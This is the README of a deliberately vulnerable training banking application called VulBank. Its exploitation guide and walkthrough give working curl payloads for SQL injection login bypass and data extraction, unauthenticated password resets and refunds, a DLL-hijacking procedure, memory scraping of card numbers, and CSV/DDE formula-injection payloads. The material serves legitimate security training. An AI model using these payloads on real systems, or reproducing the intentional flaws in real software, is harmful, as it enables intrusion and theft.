# VACA VulBank — Vulnerable Application Challenge Arena

**Version:** 1.1.0  
**Purpose:** Authorized security training & penetration testing practice  
**Architecture:** Win32 C application with embedded HTTP server (no dependencies)  
**License:** For authorized security testing only  

---

## Documentation Index

| File | Description |
|---|---|
| [`VULNERABILITIES.md`](VULNERABILITIES.md) | **Full Vulnerability Report** — 53 findings across 12 categories (SQLi, IDOR, crypto flaws, CSV injection, race conditions, etc.) with severity, location, exploitation steps, and evidence for each |
| [`report.html`](report.html) | **Interactive HTML Report** — Same 53 findings in a styled, browseable web page with severity badges, category grouping, and copy-paste exploitation commands. Open in any browser. |
| [`README.md`](README.md) | This file — Project overview, quick start, banking features, API reference, and vulnerability guide |
| `build.bat` | Windows build script (MinGW GCC) — compiles all C sources into VACA-VulBank.exe |
| `docs/` | Docker configs, exported data samples, and additional references |

---

## New in v1.1.0 — Banking Features

### Account-to-Account Transfer
- **GUI:** Main Menu → Send Money
- **API:** `GET /api/transfer?from=X&to=Y&amount=Z&desc=...`
- Search for users, select recipient, enter amount and reference
- Routes through Burp Suite proxy when enabled
- **VULN:** SQL injection in all fields, IDOR in from_user_id, race condition

### Deposit / Withdraw
- **GUI:** Main Menu → Deposit
- **API:** `GET /api/deposit?user_id=X&amount=Y&method=Z`
- Enter positive amount to deposit, **negative amount to withdraw**
- **VULN:** Negative amounts = unauthorized withdrawal, SQL injection

### Loan Management
- **GUI:** Main Menu → Loans
- **API:** `GET /api/loans/apply?user_id=X&amount=Y&interest=Z&purpose=...`
- **API:** `GET /api/loans/approve?loan_id=X`
- Apply for loans with user-set interest rate, then self-approve
- **VULN:** Self-approval (no admin), 0% interest, SQL injection, no credit check

### Transaction History
- **GUI:** Main Menu → History
- **API:** `GET /api/transactions?user_id=X&filter=all|sent|received`
- Filter by All / Sent / Received, export to CSV
- **VULN:** CSV injection, SQL injection, information disclosure

### API Endpoints Added
| Endpoint | Method | Description |
|---|---|---|
| `/api/balance?user_id=X` | GET | Check account balance |
| `/api/transfer?from=X&to=Y&amount=Z` | GET | Send money (A→B) |
| `/api/transactions?user_id=X&filter=` | GET | Transaction history |
| `/api/users/search?q=X` | GET | Search users by username |
| `/api/deposit?user_id=X&amount=Y` | GET | Deposit / withdraw funds |
| `/api/loans/apply?user_id=X&amount=Y` | GET | Apply for a loan |
| `/api/loans?user_id=X` | GET | List loans |
| `/api/loans/approve?loan_id=X` | GET | Approve a loan |

---

## Quick Start

### Prerequisites
- Windows 7 / 10 / 11 (x64)
- No dependencies required — the EXE is self-contained
- (Optional) curl.exe for API testing — included in Windows 10/11, or download from https://curl.se/

### Running the Application

```cmd
# 1. Download or copy VulnBankApp.exe to a folder
# 2. Double-click VulnBankApp.exe (or run from CMD)
VulnBankApp.exe

# 3. A message box will appear confirming the server is running
# 4. Click OK — the app stays running in the background (check System Tray)
```

### Verifying It's Running

```cmd
# Test the server is responding:
curl http://127.0.0.1:47823/api/admin

# Expected response:
{"status":"admin_panel","message":"No authentication required"}
```

If you see this, the server is running. If not, check Windows Firewall — ensure localhost connections on port 47823 are allowed.

---

## Vulnerability Categories & Exploitation Guide

### A. Application Security

---

#### VULN-01: Embedded HTTP Server Exposing Sensitive REST API Endpoints

**Location:** `httpserver.c`, `api.c`  
**Risk:** The application runs an HTTP server on `127.0.0.1:47823` that exposes 10+ API endpoints. Any process or user on the same machine can access these endpoints.

**Exploitation:**
```cmd
curl http://127.0.0.1:47823/api/admin
curl http://127.0.0.1:47823/api/users
curl http://127.0.0.1:47823/api/config
```

**Observation:** The API returns sensitive data (credit cards, API keys, Docker config) without any authentication.

---

#### VULN-02: Missing Authentication on Sensitive API Functions

**Location:** `api.c` — `/api/admin`, `/api/admin/refund`, `/api/users`, `/api/reset_password`  
**Risk:** All API endpoints are accessible without any authentication token or session.

**Exploitation:**
```cmd
# Access admin panel without login:
curl http://127.0.0.1:47823/api/admin

# Process refund without authentication:
curl "http://127.0.0.1:47823/api/admin/refund?user_id=1&amount=99999"

# List all users and credit cards:
curl http://127.0.0.1:47823/api/users
```

**Observation:** The `/api/admin` endpoint returns `"No authentication required"` — confirming the vulnerability.

---

#### VULN-03: Hardcoded Default Credentials

**Location:** `auth.c` — `SeedDefaultUsers()` function  
**Risk:** Default credentials are hardcoded in the source code and database.

**Credentials:**
| Username | Password | Role | Balance |
|----------|----------|------|---------|
| admin | admin | admin | 99999.99 |
| user | user123 | user | 5000.00 |
| manager | manager1 | manager | 25000.00 |

**Exploitation:**
```cmd
curl "http://127.0.0.1:47823/api/login?username=admin&password=admin"
```

**Observation:** Returns a token confirming successful login. These credentials can also be found by running `strings VulnBankApp.exe | findstr admin`.

---

#### VULN-04: SQL Injection

**Location:** `database.c` — `LoginUser()`, `database.h` — `QuerySQL()`  
**Risk:** All SQL queries use string concatenation instead of parameterized queries. User input is directly interpolated into SQL statements.

**Exploitation:**
```cmd
# Basic SQL injection — bypass login:
curl "http://127.0.0.1:47823/api/login?username=admin' OR '1'='1&password=x"

# Union-based SQL injection — extract data:
curl "http://127.0.0.1:47823/api/search?q=' UNION SELECT id,username,password,credit_card FROM users--"

# Blind SQL injection — test conditions:
curl "http://127.0.0.1:47823/api/login?username=admin' AND 1=1--&password=x"
curl "http://127.0.0.1:47823/api/login?username=admin' AND 1=2--&password=x"

# Update query injection via password reset:
curl "http://127.0.0.1:47823/api/reset_password?username=admin' SET role='superadmin' WHERE 1=1--&new_password=test"
```

**Observation:** The `' OR '1'='1` payload logs in as admin without knowing the password.

---

#### VULN-05: Insecure HTTP Communication (No TLS)

**Location:** `httpserver.c`  
**Risk:** The HTTP server uses plaintext HTTP. All data — including credentials, credit cards, and API responses — is transmitted in cleartext on localhost.

**Exploitation:**
```cmd
# Start a listener to capture traffic:
netstat -ano | findstr 47823

# All traffic is visible to any process on the machine
# Use Wireshark or tcpview to monitor
```

**Observation:** No HTTPS, no encryption — all traffic is plaintext.

---

### B. Binary and Application Integrity

---

#### VULN-06: DLL Hijacking (Search Order Hijacking)

**Location:** `dll_hijack.c` — `LoadPluginDll()`  
**Risk:** The application calls `LoadLibraryA("cryptopp.dll")` without specifying a full path. Windows searches the current directory first, then system directories.

**Exploitation:**
```cmd
# 1. Compile the malicious DLL:
x86_64-w64-mingw32-gcc -shared -o cryptopp.dll plugins/placeholder.c

# 2. Place it next to VulnBankApp.exe:
copy cryptopp.dll C:\VulnBankApp\

# 3. Run VulnBankApp.exe — the malicious DLL loads automatically
```

**Observation:** The DLL executes with the application's privileges. The placeholder DLL shows a message box and launches calc.exe as proof of code execution.

---

#### VULN-07: Unsigned Application & DLLs

**Risk:** The EXE and all DLLs are unsigned. There is no Authenticode signature. An attacker can modify the EXE or replace any DLL without detection.

**Exploitation:**
```cmd
# Check if signed:
sigcheck VulnBankApp.exe
# Expected: "Signed: 0" (not signed)
```

---

#### VULN-08: Missing Control Flow Guard (CFG)

**Risk:** The binary was compiled with MinGW which does not emit CFG tables. Memory corruption exploits (ROP chains, vtable hijacking) are easier to execute.

**Detection:**
```cmd
# Using dumpbin or PE parser:
dumpbin /headers VulnBankApp.exe | find "Guard"
# Expected: No CFG guards
```

---

### C. Cryptography and Secrets Management

---

#### VULN-09: Self-Signed TLS Certificate

**Location:** `tls_server.c`  
**Risk:** The application generates a self-signed certificate at runtime. There is no CA chain or certificate pinning.

**Exploitation:**
```cmd
# Extract the generated cert from %APPDATA%\VulnBank\
dir %APPDATA%\VulnBank\*.pem
```

**Observation:** Anyone can MITM since there's no trust anchor.

---

#### VULN-10: Insecure Certificate TOFU (Trust On First Use)

**Location:** `tls_server.c` — `ValidateCertificate()`  
**Risk:** The validation function always returns TRUE — it accepts any certificate, including attacker-generated ones.

```c
BOOL ValidateCertificate(const char* certPath) {
    return TRUE;  // Always trusts
}
```

---

#### VULN-11: Plaintext Secrets in Database

**Location:** `database.c`  
**Risk:** The SQLite database stores all secrets in plaintext — no encryption at rest.

**Data stored in plaintext:**
- Credit card numbers (`4111111111111111`)
- CVV codes (`123`)
- Expiry dates (`12/26`)
- API keys (`sk_test_4eC39HqLyjWDarjtT1zdp7dc`)
- Encryption key (`VulnBank-SuperSecret-Key-2024`)
- Docker config with passwords

**Exploitation:**
```cmd
# The database file is at:
%APPDATA%\VulnBank\vulnbank.db

# Open with any SQLite browser or:
sqlite3 "%APPDATA%\VulnBank\vulnbank.db"
sqlite> .dump
```

**Observation:** All data is readable without any decryption.

---

#### VULN-12: Sensitive Data in Memory (Plaintext)

**Location:** `card_manager.c`  
**Risk:** Credit card data is stored in plaintext struct arrays in the application's memory space.

**Exploitation:**
```cmd
# 1. Run VulnBankApp.exe
# 2. Open HxD (https://mh-nexus.de/en/hxd/)
# 3. Click "Open RAM" → Select VulnBankApp.exe
# 4. Search for: 4111111111111111
# 5. The card number, CVV, and expiry are all visible in plaintext
```

**Observation:** Credit card data can be read directly from process memory using a hex editor or Cheat Engine.

---

#### VULN-13: Password Reset via API (No Auth)

**Location:** `api.c` — `/api/reset_password`  
**Risk:** Anyone can change any user's password without authentication.

**Exploitation:**
```cmd
# Change admin password without knowing current password:
curl "http://127.0.0.1:47823/api/reset_password?username=admin&new_password=hacked"

# Now login with new password:
curl "http://127.0.0.1:47823/api/login?username=admin&password=hacked"
```

**Observation:** Similar to Juice Shop's password reset vulnerability.

---

### D. Configuration and Deployment

---

#### VULN-14: Master Lock Bypass via File Edit

**Location:** `master_lock.c`  
**Risk:** The master lock state is stored in a plaintext file at `%APPDATA%\VulnBank\lock.cfg`.

**Exploitation:**
```cmd
# 1. Lock the app (via API):
curl "http://127.0.0.1:47823/api/lock/lock"

# 2. Check status:
curl "http://127.0.0.1:47823/api/lock/status"
# Returns: {"locked":true}

# 3. Bypass — edit the lock file directly:
notepad %APPDATA%\VulnBank\lock.cfg
# Change "LOCKED" to "UNLOCKED" and save

# 4. Verify bypass:
curl "http://127.0.0.1:47823/api/lock/status"
# Returns: {"locked":false}
```

**Observation:** Also bypassable via API without auth:
```cmd
curl "http://127.0.0.1:47823/api/lock/unlock"
```

---

#### VULN-15: Hardcoded API Keys and Docker Config

**Location:** `database.c`  
**Risk:** API keys and Docker configuration are hardcoded in the database initialization.

```sql
INSERT INTO config VALUES ('api_key', 'sk_test_4eC39HqLyjWDarjtT1zdp7dc');
INSERT INTO config VALUES ('docker_config', '{"image":"vulnbank:latest","env":["DB_PASS=root"]}');
```

**Exploitation:**
```cmd
curl http://127.0.0.1:47823/api/config
```

**Observation:** Returns the API key and Docker configuration in plaintext.

---

#### VULN-16: CSV Injection

**Location:** `csv_export.c`, `api.c` — `/api/export/csv`  
**Risk:** The CSV export does not sanitize user-controlled data. Excel formulas in cells are executed when the CSV is opened.

**Exploitation:**
```cmd
# 1. Export CSV via API:
curl "http://127.0.0.1:47823/api/export/csv" > output.csv

# 2. Open output.csv in Microsoft Excel
# 3. Excel will show warnings about formulas — click "Enable"
# 4. The injected formulas execute:
```

**Injected payloads in the CSV:**
```
=CMD|'/C calc'!A0          — Launches calculator
=HYPERLINK("...","Click")  — Phishing link
=DDE("cmd";"/C calc";...)  — DDE command execution
```

---

#### VULN-17: Reverse Engineering — Extract Credentials via Strings

**Risk:** All credentials, API keys, and configuration are visible in the binary as plaintext strings.

**Exploitation:**
```cmd
strings VulnBankApp.exe | findstr /i "admin password key secret"
```

**Expected output:**
```
admin / admin (hardcoded credentials)
sk_test_4eC39HqLyjWDarjtT1zdp7dc (API key)
VulnBank-SuperSecret-Key-2024 (encryption key)
DB_PASS=root (database password)
```

---

## Complete Exploitation Walkthrough (30 minutes)

### Step 1: Reconnaissance
```cmd
# Check what's running:
curl http://127.0.0.1:47823/api/admin
curl http://127.0.0.1:47823/api/config
```

### Step 2: Extract Data via SQL Injection
```cmd
# Bypass login:
curl "http://127.0.0.1:47823/api/login?username=admin' OR '1'='1&password=x"

# Dump all users and credit cards:
curl http://127.0.0.1:47823/api/users
```

### Step 3: Privilege Escalation
```cmd
# Change admin password:
curl "http://127.0.0.1:47823/api/reset_password?username=admin&new_password=owned"

# Process refund to any account:
curl "http://127.0.0.1:47823/api/admin/refund?user_id=1&amount=999999"
```

### Step 4: Binary Exploitation
```cmd
# Place malicious DLL for hijacking:
copy malicious.dll cryptopp.dll
# (place next to VulnBankApp.exe, then restart)
```

### Step 5: Memory Analysis
```cmd
# Use HxD to search process memory for "4111111111111111"
# Cards are stored in plaintext in global memory array
```

---

## Building from Source (Optional)

If you want to modify or rebuild:

```cmd
# Install MSYS2 from https://www.msys2.org/
# Then in MSYS2 MinGW64 terminal:
pacman -S mingw-w64-x86_64-gcc make

# Build:
cd /c/VulnBankApp
gcc -o VulnBankApp.exe main.c httpserver.c database.c auth.c api.c \
    dll_hijack.c csv_export.c master_lock.c card_manager.c \
    tls_server.c sqlite3.c \
    -lws2_32 -lcrypt32 -lshlwapi \
    -O0 -g -no-pie -fno-stack-protector \
    -D_CRT_SECURE_NO_WARNINGS -D_WIN32_WINNT=0x0601 \
    -mwindows -DSQLITE_THREADSAFE=1
```

---

## License & Disclaimer

This application is designed **ONLY** for authorized security training and penetration testing. 
- Do not use on production systems
- Do not distribute as legitimate software
- The vulnerabilities are intentional for educational purposes
- The developer is not responsible for misuse

**Authorized testing only.**